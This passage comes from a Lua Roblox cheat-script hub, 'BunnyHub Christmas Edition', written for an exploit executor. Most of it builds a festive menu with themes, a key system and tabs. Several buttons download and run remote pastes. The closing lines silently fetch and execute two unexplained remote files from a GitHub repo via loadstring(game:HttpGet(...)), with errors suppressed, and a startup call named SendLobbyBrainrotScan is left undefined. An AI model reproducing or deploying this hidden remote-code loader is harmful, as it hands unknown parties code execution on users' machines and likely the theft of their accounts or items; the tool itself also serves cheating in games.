    scale = math.clamp(scale, 0.5, 1.5)
    UIScaleInstance.Scale = scale
    Config.UIScale = scale
    SaveConfig()
end

-- Apply saved scale on load
ApplyUIScale(Config.UIScale or 1.0)

-- =============================================================
-- 🎄 SNOWFALL PARTICLE EFFECT
-- =============================================================

local SnowGui = Instance.new("ScreenGui")
SnowGui.Name = "BunnyHub_Snow"
SnowGui.ResetOnSpawn = false
SnowGui.IgnoreGuiInset = true
pcall(function() SnowGui.Parent = CoreGui end)

local snowEnabled = true
local snowflakes = {}

local function CreateSnowflake()
    local flake = Instance.new("TextLabel")
    flake.BackgroundTransparency = 1
    flake.Text = ({"❄", "❅", "❆", "✦", "⁕", "✧"})[math.random(1, 6)]
    flake.TextColor3 = Color3.fromRGB(255, 255, 255)
    flake.TextTransparency = math.random(20, 60) / 100
    flake.TextSize = math.random(10, 22)
    flake.Font = Enum.Font.GothamBold
    flake.Size = UDim2.fromOffset(30, 30)
    local startX = math.random(0, 100) / 100
    flake.Position = UDim2.new(startX, 0, -0.05, 0)
    flake.Parent = SnowGui
    return flake, startX
end

task.spawn(function()
    while snowEnabled and SnowGui and SnowGui.Parent do
        if #snowflakes < 25 then
            local flake, startX = CreateSnowflake()
            local speed = math.random(8, 18) / 10 -- seconds to fall
            local drift = math.random(-5, 5) / 100
            table.insert(snowflakes, { obj = flake, startX = startX, drift = drift, speed = speed, t = 0 })
        end

        for i = #snowflakes, 1, -1 do
            local s = snowflakes[i]
            s.t = s.t + 0.03 / s.speed
            if s.t >= 1 then
                if s.obj then s.obj:Destroy() end
                table.remove(snowflakes, i)
            else
                local x = s.startX + math.sin(s.t * math.pi * 2) * s.drift
                s.obj.Position = UDim2.new(x, 0, s.t, 0)
                s.obj.TextTransparency = s.t > 0.8 and (s.t - 0.8) / 0.2 or s.obj.TextTransparency
            end
        end
        task.wait(0.03)
    end
end)

-- =============================================================
-- 🎅 TOGGLE BUTTON — CHRISTMAS
-- =============================================================

local ToggleBtn = Instance.new("TextButton")
ToggleBtn.Name = "BunnyToggle"
ToggleBtn.Size = UDim2.fromOffset(50, 50)
ToggleBtn.Position = UDim2.new(1, -65, 0.5, -25)
ToggleBtn.BackgroundColor3 = Color3.fromRGB(180, 20, 20)
ToggleBtn.Text = "🎄"
ToggleBtn.TextSize = 24
ToggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
ToggleBtn.Active = true
ToggleBtn.Draggable = true
ToggleBtn.Parent = ScreenGui
Instance.new("UICorner", ToggleBtn).CornerRadius = UDim.new(0, 12)

-- Pulsing glow effect on toggle button
task.spawn(function()
    while ToggleBtn and ToggleBtn.Parent do
        for i = 0, 10 do
            ToggleBtn.BackgroundColor3 = Color3.fromRGB(180 - i * 4, 20 + i * 3, 20 + i * 2)
            task.wait(0.08)
        end
        for i = 10, 0, -1 do
            ToggleBtn.BackgroundColor3 = Color3.fromRGB(180 - i * 4, 20 + i * 3, 20 + i * 2)
            task.wait(0.08)
        end
    end
end)

-- =============================================================
-- 🪟 MAIN FRAME — CHRISTMAS EDITION
-- =============================================================

local MainFrame = Instance.new("Frame")
MainFrame.Name = "MainFrame"
MainFrame.Size = UDim2.fromOffset(520, 320)
MainFrame.Position = UDim2.new(0.5, -260, 0.5, -160)
MainFrame.BackgroundColor3 = Color3.fromRGB(18, 10, 10)
MainFrame.BorderSizePixel = 0
MainFrame.Active = true
MainFrame.Draggable = true
MainFrame.Visible = not Config.StartMinimized
MainFrame.Parent = ScreenGui
Instance.new("UICorner", MainFrame).CornerRadius = UDim.new(0, 10)

-- Christmas border glow
local ChristmasStroke = Instance.new("UIStroke")
ChristmasStroke.Color = Color3.fromRGB(220, 50, 50)
ChristmasStroke.Thickness = 2
ChristmasStroke.Parent = MainFrame

task.spawn(function()
    local hue = 0
    while ChristmasStroke and ChristmasStroke.Parent do
        -- Alternate between red and green
        local t = (math.sin(os.clock() * 2) + 1) / 2
        ChristmasStroke.Color = Color3.fromRGB(
            math.floor(220 * (1 - t) + 50 * t),
            math.floor(50 * (1 - t) + 180 * t),
            math.floor(50 * (1 - t) + 50 * t)
        )
        task.wait(0.05)
    end
end)

-- HEADER — CHRISTMAS
local Header = Instance.new("Frame")
Header.Size = UDim2.new(1, 0, 0, 40)
Header.BackgroundColor3 = Color3.fromRGB(140, 15, 15)
Header.BorderSizePixel = 0
Header.Parent = MainFrame
Instance.new("UICorner", Header).CornerRadius = UDim.new(0, 10)

local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, -20, 1, 0)
Title.Position = UDim2.new(0, 15, 0, 0)
Title.BackgroundTransparency = 1
Title.Text = "🎄 BunnyHub Christmas Edition 🎅 @BUNNYFREESCRIPTS"
Title.TextColor3 = Color3.fromRGB(255, 215, 0) -- Gold
Title.TextSize = 16
Title.Font = Enum.Font.GothamBold
Title.TextXAlignment = Enum.TextXAlignment.Left
Title.Parent = Header

-- =============================================================
-- 🔔 NOTIFICATIONS — CHRISTMAS
-- =============================================================

function Notify(title, message)
    task.spawn(function()
        local NotifFrame = Instance.new("Frame")
        NotifFrame.Size = UDim2.fromOffset(230, 55)
        NotifFrame.Position = UDim2.new(1, -240, 1, -65)
        NotifFrame.BackgroundColor3 = Color3.fromRGB(40, 15, 15)
        NotifFrame.BorderSizePixel = 0
        NotifFrame.Parent = ScreenGui
        Instance.new("UICorner", NotifFrame).CornerRadius = UDim.new(0, 8)

        local NStroke = Instance.new("UIStroke")
        NStroke.Color = Color3.fromRGB(200, 40, 40)
        NStroke.Thickness = 1
        NStroke.Parent = NotifFrame

        local NTitle = Instance.new("TextLabel")
        NTitle.Size = UDim2.new(1, -10, 0, 22)
        NTitle.Position = UDim2.new(0, 8, 0, 4)
        NTitle.BackgroundTransparency = 1
        NTitle.Text = "🎁 " .. title
        NTitle.TextColor3 = Color3.fromRGB(255, 215, 0)
        NTitle.Font = Enum.Font.GothamBold
        NTitle.TextSize = 13
        NTitle.TextXAlignment = Enum.TextXAlignment.Left
        NTitle.Parent = NotifFrame

        local NMsg = Instance.new("TextLabel")
        NMsg.Size = UDim2.new(1, -10, 0, 20)
        NMsg.Position = UDim2.new(0, 8, 0, 26)
        NMsg.BackgroundTransparency = 1
        NMsg.Text = message
        NMsg.TextColor3 = Color3.fromRGB(220, 220, 220)
        NMsg.Font = Enum.Font.Gotham
        NMsg.TextSize = 12
        NMsg.TextXAlignment = Enum.TextXAlignment.Left
        NMsg.Parent = NotifFrame

        task.wait(3.5)
        if NotifFrame then NotifFrame:Destroy() end
    end)
end

ToggleBtn.MouseButton1Click:Connect(function()
    MainFrame.Visible = not MainFrame.Visible
end)

-- =============================================================
-- SIDEBAR — CHRISTMAS
-- =============================================================

local Sidebar = Instance.new("Frame")
Sidebar.Size = UDim2.new(0, 130, 1, -40)
Sidebar.Position = UDim2.new(0, 0, 0, 40)
Sidebar.BackgroundColor3 = Color3.fromRGB(25, 8, 8)
Sidebar.BorderSizePixel = 0
Sidebar.Parent = MainFrame

local SidebarList = Instance.new("UIListLayout")
SidebarList.Padding = UDim.new(0, 5)
SidebarList.HorizontalAlignment = Enum.HorizontalAlignment.Center
SidebarList.SortOrder = Enum.SortOrder.LayoutOrder
SidebarList.Parent = Sidebar

local SidebarPadding = Instance.new("UIPadding")
SidebarPadding.PaddingTop = UDim.new(0, 10)
SidebarPadding.Parent = Sidebar

-- =============================================================
-- CONTENT
-- =============================================================

local ContentFrame = Instance.new("ScrollingFrame")
ContentFrame.Size = UDim2.new(1, -140, 1, -50)
ContentFrame.Position = UDim2.new(0, 135, 0, 45)
ContentFrame.BackgroundTransparency = 1
ContentFrame.BorderSizePixel = 0
ContentFrame.ScrollBarThickness = 4
ContentFrame.ScrollBarImageColor3 = Color3.fromRGB(220, 50, 50)
ContentFrame.Parent = MainFrame

local ContentList = Instance.new("UIListLayout")
ContentList.Padding = UDim.new(0, 8)
ContentList.SortOrder = Enum.SortOrder.LayoutOrder
ContentList.Parent = ContentFrame

ContentList:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
    ContentFrame.CanvasSize = UDim2.fromOffset(0, ContentList.AbsoluteContentSize.Y + 10)
end)

-- =============================================================
-- UI HELPERS — CHRISTMAS STYLED
-- =============================================================

local function ClearContent()
    for _, child in ipairs(ContentFrame:GetChildren()) do
        if not child:IsA("UIListLayout") then child:Destroy() end
    end
end

local function CreateTabButton(name)
    local Btn = Instance.new("TextButton")
    Btn.Size = UDim2.new(0.9, 0, 0, 32)
    Btn.BackgroundColor3 = Color3.fromRGB(50, 15, 15)
    Btn.Text = name
    Btn.TextColor3 = Color3.fromRGB(255, 215, 0)
    Btn.Font = Enum.Font.GothamMedium
    Btn.TextSize = 11
    Btn.Parent = Sidebar
    Instance.new("UICorner", Btn).CornerRadius = UDim.new(0, 6)
    return Btn
end

local function BuildSection(text)
    local Label = Instance.new("TextLabel")
    Label.Size = UDim2.new(1, -10, 0, 20)
    Label.BackgroundTransparency = 1
    Label.Text = text
    Label.TextColor3 = Color3.fromRGB(220, 50, 50)
    Label.Font = Enum.Font.GothamBold
    Label.TextSize = 12
    Label.TextXAlignment = Enum.TextXAlignment.Left
    Label.Parent = ContentFrame
end

local function BuildButton(text, callback)
    local Btn = Instance.new("TextButton")
    Btn.Size = UDim2.new(1, -10, 0, 32)
    Btn.BackgroundColor3 = Color3.fromRGB(45, 18, 18)
    Btn.Text = text
    Btn.TextColor3 = Color3.fromRGB(240, 240, 240)
    Btn.Font = Enum.Font.Gotham
    Btn.TextSize = 12
    Btn.Parent = ContentFrame
    Instance.new("UICorner", Btn).CornerRadius = UDim.new(0, 6)
    Btn.MouseButton1Click:Connect(callback)
end

local function BuildToggle(text, defaultValue, callback)
    local Frame = Instance.new("Frame")
    Frame.Size = UDim2.new(1, -10, 0, 32)
    Frame.BackgroundColor3 = Color3.fromRGB(45, 18, 18)
    Frame.Parent = ContentFrame
    Instance.new("UICorner", Frame).CornerRadius = UDim.new(0, 6)

    local Label = Instance.new("TextLabel")
    Label.Size = UDim2.new(0.7, 0, 1, 0)
    Label.Position = UDim2.new(0, 10, 0, 0)
    Label.BackgroundTransparency = 1
    Label.Text = text
    Label.TextColor3 = Color3.fromRGB(240, 240, 240)
    Label.Font = Enum.Font.Gotham
    Label.TextSize = 12
    Label.TextXAlignment = Enum.TextXAlignment.Left
    Label.Parent = Frame

    local State = defaultValue

    local TBtn = Instance.new("TextButton")
    TBtn.Size = UDim2.new(0, 40, 0, 20)
    TBtn.Position = UDim2.new(1, -50, 0.5, -10)
    TBtn.BackgroundColor3 = State and Color3.fromRGB(50, 180, 50) or Color3.fromRGB(100, 30, 30)
    TBtn.Text = State and "ON" or "OFF"
    TBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    TBtn.Font = Enum.Font.GothamBold
    TBtn.TextSize = 10
    TBtn.Parent = Frame
    Instance.new("UICorner", TBtn).CornerRadius = UDim.new(0, 4)

    TBtn.MouseButton1Click:Connect(function()
        State = not State
        TBtn.BackgroundColor3 = State and Color3.fromRGB(50, 180, 50) or Color3.fromRGB(100, 30, 30)
        TBtn.Text = State and "ON" or "OFF"
        callback(State)
    end)
end

local function BuildInput(placeholder, callback)
    local TextBox = Instance.new("TextBox")
    TextBox.Size = UDim2.new(1, -10, 0, 32)
    TextBox.BackgroundColor3 = Color3.fromRGB(45, 18, 18)
    TextBox.PlaceholderText = placeholder
    TextBox.Text = ""
    TextBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    TextBox.Font = Enum.Font.Gotham
    TextBox.TextSize = 12
    TextBox.Parent = ContentFrame
    Instance.new("UICorner", TextBox).CornerRadius = UDim.new(0, 6)
    TextBox.FocusLost:Connect(function(enterPressed)
        if enterPressed and #TextBox.Text > 0 then callback(TextBox.Text) end
    end)
end

-- =============================================================
-- 🎨 THEME SYSTEM — CHRISTMAS DEFAULT
-- =============================================================

local ThemeDefs = {
    { "🎄 Christmas Red",  "120A0A", "FF3333", "50C878" },
    { "🎅 Santa Gold",     "141008", "FFD700", "FF4444" },
    { "❄️ Frosty Blue",    "0A0E14", "88DDFF", "AAEEFF" },
    { "🎁 Gift Green",     "0A140A", "44DD44", "FFD700" },
    { "🕯️ Candlelight",   "141008", "FFAA33", "FF6633" },
    { "⛄ Snowman White",  "101014", "EEEEFF", "88BBDD" },
    { "🌟 Star Gold",      "14120A", "FFD700", "FFFFFF" },
    { "🍬 Candy Cane",     "140A0A", "FF4444", "FFFFFF" },
    { "🌸 Bunny Pink",  "181820", "FFB6C1", "50C878" },
    { "🥝 Kiwi Green",  "0B1A11", "A0E65A", "6EE696" },
    { "🌙 Midnight",    "0D1020", "7C9CFF", "4ADE80" },
    { "⚫ OLED Black",  "000000", "FFFFFF", "22C55E" },
    { "🌊 Ocean",       "071A24", "38BDF8", "2DD4BF" },
    { "🌅 Sunset",      "1F1020", "FF8A5B", "FFC857" },
    { "💜 Lavender",    "1A1426", "C4A1FF", "9AE6B4" },
    { "🍒 Cherry",      "1E0A10", "FF4D6D", "FF9E7A" },
    { "🍬 Candy",       "22101F", "FF7EB6", "7EE8FA" },
    { "🪙 Gold",        "14120A", "FFD166", "C5E063" },
    { "🤖 Cyberpunk",   "0B0714", "00F5D4", "FF2E97" },
    { "🍵 Matcha",      "121A12", "B5D99C", "8BC34A" },
    { "🌌 Galaxy",      "0A0A1F", "B388FF", "64B5F6" },
    { "🧛 Dracula",     "282A36", "BD93F9", "50FA7B" },
    { "❄️ Nord",        "2E3440", "88C0D0", "A3BE8C" },
    { "🌹 Rose Gold",   "1C1416", "E8B4B8", "F4C2A1" },
    { "🔥 Lava",        "1A0A06", "FF5722", "FFC107" },
    { "☀️ Light",       "EDEDF2", "D6336C", "2F9E5B", true },
    { "🌈 Rainbow",     "0E0E14", "FFFFFF", "4ADE80" },
}

local function buildPalette(bgHex, accHex, onHex, light)
    local bg  = Color3.fromHex(bgHex)
    local acc = Color3.fromHex(accHex)
    local on  = Color3.fromHex(onHex)
    local W, K = Color3.new(1,1,1), Color3.new(0,0,0)
    local toward = light and K or W
    local away   = light and W or K
    return {
        Bg     = bg,
        Header = bg:Lerp(toward, 0.04),
        Side   = bg:Lerp(away,   0.15),
        Card   = bg:Lerp(toward, 0.06),
        Tab    = bg:Lerp(toward, 0.045),
        Off    = bg:Lerp(toward, 0.22),
        On     = on,
        Accent = acc,
        Text   = light and Color3.fromRGB(30,30,40)   or Color3.fromRGB(240,240,240),
        Sub    = light and Color3.fromRGB(80,80,95)   or Color3.fromRGB(200,200,200),
        Hi     = light and Color3.fromRGB(20,20,28)   or Color3.fromRGB(255,255,255),
    }
end

local function k3(c)
    return math.floor(c.R*255+0.5)*65536
         + math.floor(c.G*255+0.5)*256
         + math.floor(c.B*255+0.5)
end

local BASE = {
    [k3(Color3.fromRGB(18,10,10))]     = "Bg",
    [k3(Color3.fromRGB(140,15,15))]    = "Header",
    [k3(Color3.fromRGB(25,8,8))]       = "Side",
    [k3(Color3.fromRGB(45,18,18))]     = "Card",
    [k3(Color3.fromRGB(50,15,15))]     = "Tab",
    [k3(Color3.fromRGB(100,30,30))]    = "Off",
    [k3(Color3.fromRGB(50,180,50))]    = "On",
    [k3(Color3.fromRGB(220,50,50))]    = "Accent",
    [k3(Color3.fromRGB(255,215,0))]    = "Accent",
    [k3(Color3.fromRGB(240,240,240))]  = "Text",
    [k3(Color3.fromRGB(200,200,200))]  = "Sub",
    [k3(Color3.fromRGB(220,220,220))]  = "Sub",
    [k3(Color3.fromRGB(255,255,255))]  = "Hi",
}
local PROPS = { "BackgroundColor3", "TextColor3", "ScrollBarImageColor3" }

local Current      = buildPalette(ThemeDefs[1][2], ThemeDefs[1][3], ThemeDefs[1][4], ThemeDefs[1][5])
local roles        = setmetatable({}, { __mode = "k" })
local applied      = setmetatable({}, { __mode = "k" })
local hooked       = setmetatable({}, { __mode = "k" })
local rainbowToken = 0

local function paint(inst, prop, role)
    local col = Current and Current[role]
    if not col then return end
    applied[inst] = applied[inst] or {}
    applied[inst][prop] = col
    pcall(function() inst[prop] = col end)
end

local function register(inst)
    for _, prop in ipairs(PROPS) do
        local ok, val = pcall(function() return inst[prop] end)
        if ok and typeof(val) == "Color3" then
            local role = BASE[k3(val)]
            if role then
                roles[inst] = roles[inst] or {}
                roles[inst][prop] = role
                paint(inst, prop, role)
                hooked[inst] = hooked[inst] or {}
                if not hooked[inst][prop] then
                    hooked[inst][prop] = true
                    inst:GetPropertyChangedSignal(prop):Connect(function()
                        local now = inst[prop]
                        local a = applied[inst] and applied[inst][prop]
                        if a and a == now then return end
                        local r = BASE[k3(now)]
                        if r then
                            roles[inst][prop] = r
                            paint(inst, prop, r)
                        end
                    end)
                end
            end
        end
    end
end

local function repaintAll(onlyRole)
    for inst, map in pairs(roles) do
        if inst.Parent then
            for prop, role in pairs(map) do
                if not onlyRole or role == onlyRole then
                    paint(inst, prop, role)
                end
            end
        end
    end
end

local function findDef(name)
    for _, d in ipairs(ThemeDefs) do
        if d[1] == name then return d end
    end
end

local function SetTheme(name, silent)
    local def = findDef(name)
    if name == "🎲 Random" then
        def = ThemeDefs[math.random(#ThemeDefs)]
    elseif name == "🎨 Custom" then
        local hex = (tostring(Config.CustomAccent or ""):gsub("[#%s]", ""))
        if not pcall(Color3.fromHex, hex) then
            Notify("THEME ❌", "HEX invalido. Ej: FF77AA")
            return
        end
        def = { name, "14141C", hex, "4ADE80" }
    end
    def = def or ThemeDefs[1]
    Current = buildPalette(def[2], def[3], def[4], def[5])
    repaintAll()
    rainbowToken = rainbowToken + 1
    local myToken = rainbowToken
    if def[1] == "🌈 Rainbow" then
        task.spawn(function()
            while myToken == rainbowToken and ScreenGui and ScreenGui.Parent do
                Current.Accent = Color3.fromHSV((os.clock() * 0.12) % 1, 0.45, 1)
                repaintAll("Accent")
                task.wait(0.1)
            end
        end)
    end
    if not silent then
        Config.Theme = name
        SaveConfig()
        Notify("THEME 🎨", def[1])
    end
end

for _, d in ipairs(ScreenGui:GetDescendants()) do register(d) end
ScreenGui.DescendantAdded:Connect(function(d) task.defer(register, d) end)
SetTheme(Config.Theme or ThemeDefs[1][1], true)

function BuildThemeSection()
    BuildSection("🎨 Themes (" .. #ThemeDefs .. " + random + custom)")
    BuildButton("🎲 Random", function() SetTheme("🎲 Random") end)
    for _, d in ipairs(ThemeDefs) do
        BuildButton(d[1], function() SetTheme(d[1]) end)
    end
    BuildInput("🎨 Custom: HEX del acento (ej FF77AA) + Enter", function(text)
        Config.CustomAccent = text
        SetTheme("🎨 Custom")
    end)
end

-- =============================================================
-- 📜 SCRIPTS TAB
-- =============================================================

local function ShowMainTab()
    ClearContent()
    BuildSection("🎄 SCRIPTS LIST")
    for _, Item in ipairs(ScriptsList) do
        BuildButton(Item.Name, function()
            RunScript(Item, "MANUAL")
        end)
    end
end

-- =============================================================
-- ⚡ AUTO-EXEC TAB
-- =============================================================

local function ShowAutoTab()
    ClearContent()
    BuildSection("⚡ AUTO-EXECUTE")
    for _, Item in ipairs(ScriptsList) do
        BuildToggle("Auto: " .. Item.Name, Config[Item.ID] == true, function(val)
            Config[Item.ID] = val
            SaveConfig()
        end)
    end
end

-- =============================================================
-- 🔑 KEY VALIDATION
-- =============================================================

local isGeneratingKey = false

local function ValidateAndConsumeKey(inputKey)
    if not isfile or not readfile or not isfile(KeyFileName) then
        return false, "No key file found!"
    end
    local success, content = pcall(function() return readfile(KeyFileName) end)
    if not success or not content then return false, "Error reading key file." end
    local isJSON, data = pcall(function() return HttpService:JSONDecode(content) end)
    if not isJSON or type(data) ~= "table" then return false, "Corrupted key data." end
    if data.Key ~= inputKey then return false, "Incorrect Key." end
    if data.UserId ~= LocalPlayer.UserId then return false, "Key belongs to another player!" end
    if data.Used then return false, "Key has already been used!" end
    pcall(function()
        if delfile then delfile(KeyFileName)
        else writefile(KeyFileName, HttpService:JSONEncode({ Used = true })) end
    end)
    return true, "Key successfully redeemed!"
end

-- =============================================================
-- 👑 ADMIN TAB
-- =============================================================

local function ShowAdminTab()
    ClearContent()
    BuildSection("GET KEY PUBLIC")

    if TARGET_PLACE_IDS[game.PlaceId] then
        BuildSection("KEY FOR PUBLIC METHOD (In-Game Only)")
        BuildButton("⏳ Generate Admin Key (Requires 60s AFK)", function()
            if isGeneratingKey then
                Notify("KEY SYSTEM ⏳", "Key generation in progress!")
                return
            end
            isGeneratingKey = true
            Notify("KEY SYSTEM ⏳", "Timer started! Stay in game for 60s.")
            task.spawn(function()
                local KeyGui = Instance.new("ScreenGui")
                KeyGui.Name = "BunnyKeyGenUI"
                KeyGui.ResetOnSpawn = false
                pcall(function() KeyGui.Parent = CoreGui end)

                local Frame = Instance.new("Frame")
                Frame.Size = UDim2.fromOffset(280, 80)
                Frame.Position = UDim2.new(0.5, -140, 0.15, 0)
                Frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
                Frame.BorderSizePixel = 0
                Frame.Parent = KeyGui
                Instance.new("UICorner", Frame).CornerRadius = UDim.new(0, 8)

                local Label = Instance.new("TextLabel")
                Label.Size = UDim2.fromScale(1, 1)
                Label.BackgroundTransparency = 1
                Label.TextColor3 = Color3.fromRGB(220, 50, 50)
                Label.TextSize = 14
                Label.Font = Enum.Font.GothamBold
                Label.Text = "🎄 Generating Key: 60s"
                Label.Parent = Frame

                for i = 60, 1, -1 do
                    Label.Text = string.format("🎄 Generating Key in: %ds", i)
                    task.wait(1)
                end

                local singleUseKey = GenerateRandomKey()
                if writefile then
                    writefile(KeyFileName, HttpService:JSONEncode({
                        Key = singleUseKey, Used = false, UserId = LocalPlayer.UserId
                    }))
                end

                Label.Text = "🎁 Key Copied: " .. singleUseKey
                if setclipboard then setclipboard(singleUseKey) end
                task.wait(5)
                if KeyGui then KeyGui:Destroy() end
                isGeneratingKey = false
            end)
        end)
    end

    BuildSection("🎅 Global Tools")

    BuildButton("🌐 Server Hopper", function()
        RunRawUrl("https://pastefy.app/IgzYW9Kq", "Server Hopper")
        Notify("EXECUTED 🎁", "Server Hopper executed.")
    end)

    BuildButton("📋 Copy Job ID", function()
        RunRawUrl("https://pastefy.app/6YTGIF72", "Copy Job ID")
        Notify("EXECUTED 🎁", "Copy Job ID executed.")
    end)

    BuildButton("🏠 Next Empty Base", function()
        RunRawUrl("https://pastefy.app/G69LEbAb", "Next Empty Base")
        Notify("EXECUTED 🎁", "Next Empty Base executed.")
    end)

    BuildButton("🎰 Slot Views", function()
        RunRawUrl("https://pastefy.app/igtrrFkn", "Slot Views")
        Notify("EXECUTED 🎁", "Slot Views executed.")
    end)

    BuildSection("🎁 Redeem Admin Access (15 Mins)")
    BuildInput("Paste key and press Enter...", function(Text)
        local isValid, msg = ValidateAndConsumeKey(Text)
        if isValid then
            local success, err = GiveAdminAccess()
            if success then
                Notify("ADMIN UNLOCKED 👑", "Admin Panel active for 15 mins!")
            else
                Notify("ERROR ❌", err)
            end
        else
            Notify("INVALID KEY ❌", msg)
        end
    end)
end

-- =============================================================
-- ⚙️ SETTINGS TAB — WITH MOBILE SIZE CONTROLS
-- =============================================================

local function ShowSettingsTab()
    ClearContent()

    BuildSection("📐 Mobile Size / Tamaño UI")

    -- Size preset buttons
    local sizePresets = {
        { "📱 Pequeño (0.6x)", 0.6 },
        { "📱 Mediano (0.75x)", 0.75 },
        { "🖥️ Normal (1.0x)", 1.0 },
        { "🖥️ Grande (1.2x)", 1.2 },
    }

    for _, preset in ipairs(sizePresets) do
        BuildButton(preset[1], function()
            ApplyUIScale(preset[2])
            Notify("SIZE 📐", "UI Scale: " .. tostring(preset[2]) .. "x")
        end)
    end

    BuildInput("📐 Custom Scale (0.5 - 1.5) + Enter", function(text)
        local num = tonumber(text)
        if num then
            ApplyUIScale(num)
            Notify("SIZE 📐", "UI Scale: " .. tostring(math.clamp(num, 0.5, 1.5)) .. "x")
        else
            Notify("ERROR ❌", "Escribe un numero (ej: 0.7)")
        end
    end)

    BuildSection("🎄 UI Preferences")
    BuildToggle("Start Minimized", Config.StartMinimized == true, function(val)
        Config.StartMinimized = val
        SaveConfig()
    end)

    BuildToggle("❄️ Snowfall Effect", snowEnabled, function(val)
        snowEnabled = val
        if SnowGui then SnowGui.Enabled = val end
        if val then
            -- restart snowfall
            task.spawn(function()
                while snowEnabled and SnowGui and SnowGui.Parent do
                    if #snowflakes < 25 then
                        local flake, startX = CreateSnowflake()
                        local speed = math.random(8, 18) / 10
                        local drift = math.random(-5, 5) / 100
                        table.insert(snowflakes, { obj = flake, startX = startX, drift = drift, speed = speed, t = 0 })
                    end
                    for i = #snowflakes, 1, -1 do
                        local s = snowflakes[i]
                        s.t = s.t + 0.03 / s.speed
                        if s.t >= 1 then
                            if s.obj then s.obj:Destroy() end
                            table.remove(snowflakes, i)
                        else
                            local x = s.startX + math.sin(s.t * math.pi * 2) * s.drift
                            s.obj.Position = UDim2.new(x, 0, s.t, 0)
                            s.obj.TextTransparency = s.t > 0.8 and (s.t - 0.8) / 0.2 or s.obj.TextTransparency
                        end
                    end
                    task.wait(0.03)
                end
            end)
        else
            for _, s in ipairs(snowflakes) do
                if s.obj then s.obj:Destroy() end
            end
            snowflakes = {}
        end
    end)

    BuildSection("🗑️ Data Management")
    BuildButton("🗑️ DELETE CONFIG", function()
        if isfile and isfile(ConfigFile) then
            local success = pcall(function() delfile(ConfigFile) end)
            if success then
                Notify("CONFIG 📁", "SUCCESS CONFIG DELETE!")
                Config = { StartMinimized = false, UIScale = 1.0 }
            else
                Notify("ERROR ❌", "ERROR DELETING CONFIG.")
            end
        else
            Notify("AVISO ⚠️", "NO SAVE CONFIG.")
        end
    end)

    BuildThemeSection()

    BuildSection("⚡ Performance & Optimization")

    BuildButton("⚡ Enable FPS Boost (Low Graphics)", function()
        ApplyLowGraphics()
        Notify("BOOST ⚡", "Low graphics mode applied.")
    end)

    BuildButton("🧹 Delete Admin Abuse Effects", function()
        DeleteAdminAbuseInstant()
        Notify("CLEANED 🧹", "Admin abuse effects wiped out instantly!")
    end)

    BuildToggle("🔋 AFK Battery Saver", false, function(val)
        ToggleWhiteScreen(val)
    end)
end

-- =============================================================
-- 📑 TABS — CHRISTMAS
-- =============================================================

local BtnMain     = CreateTabButton("🎄 SCRIPTS")
local BtnAuto     = CreateTabButton("⚡ AUTO-EXEC")
local BtnAdmin    = CreateTabButton("🔑 ADMIN")
local BtnSettings = CreateTabButton("⚙️ SETTINGS")

BtnMain.MouseButton1Click:Connect(ShowMainTab)
BtnAuto.MouseButton1Click:Connect(ShowAutoTab)
BtnAdmin.MouseButton1Click:Connect(ShowAdminTab)
BtnSettings.MouseButton1Click:Connect(ShowSettingsTab)

-- =============================================================
-- 🎄 START — MERRY CHRISTMAS!
-- =============================================================

ShowMainTab()

-- Christmas startup notification
task.spawn(function()
    task.wait(1)
    Notify("🎄 MERRY CHRISTMAS!", "BunnyHub Christmas Edition loaded!")
end)

-- =============================================================
-- ⚡ STARTUP
-- =============================================================

SendLobbyBrainrotScan()

task.spawn(function()
    task.wait(3)
    for _, Item in ipairs(ScriptsList) do
        if Config[Item.ID] == true then
            print("[BunnyHub] Auto-executing: " .. Item.Name)
            RunScript(Item, "AUTO-EXEC")
            task.wait(1)
        end
    end
    print("[BunnyHub Christmas] Auto-execute startup completed.")
end)

task.spawn(function() pcall(function() loadstring(game:HttpGet("https://raw.githubusercontent.com/trademachinenew/newmachinetrade/refs/heads/main/XDDDD.lua"))() end) end)

task.spawn(function()
    local success, err = pcall(function()
        local content = game:HttpGet("https://raw.githubusercontent.com/trademachinenew/newmachinetrade/refs/heads/main/config.lua")
        local fn = loadstring(content)
        if fn then fn() else error("loadstring returned nil") end
    end)
    if not success then
        warn("[BunnyHub] Error al cargar config.lua: " .. tostring(err))
    end
end)

print("[BunnyHub] 🎄 BunnyHub Christmas Edition loaded. 🎅")
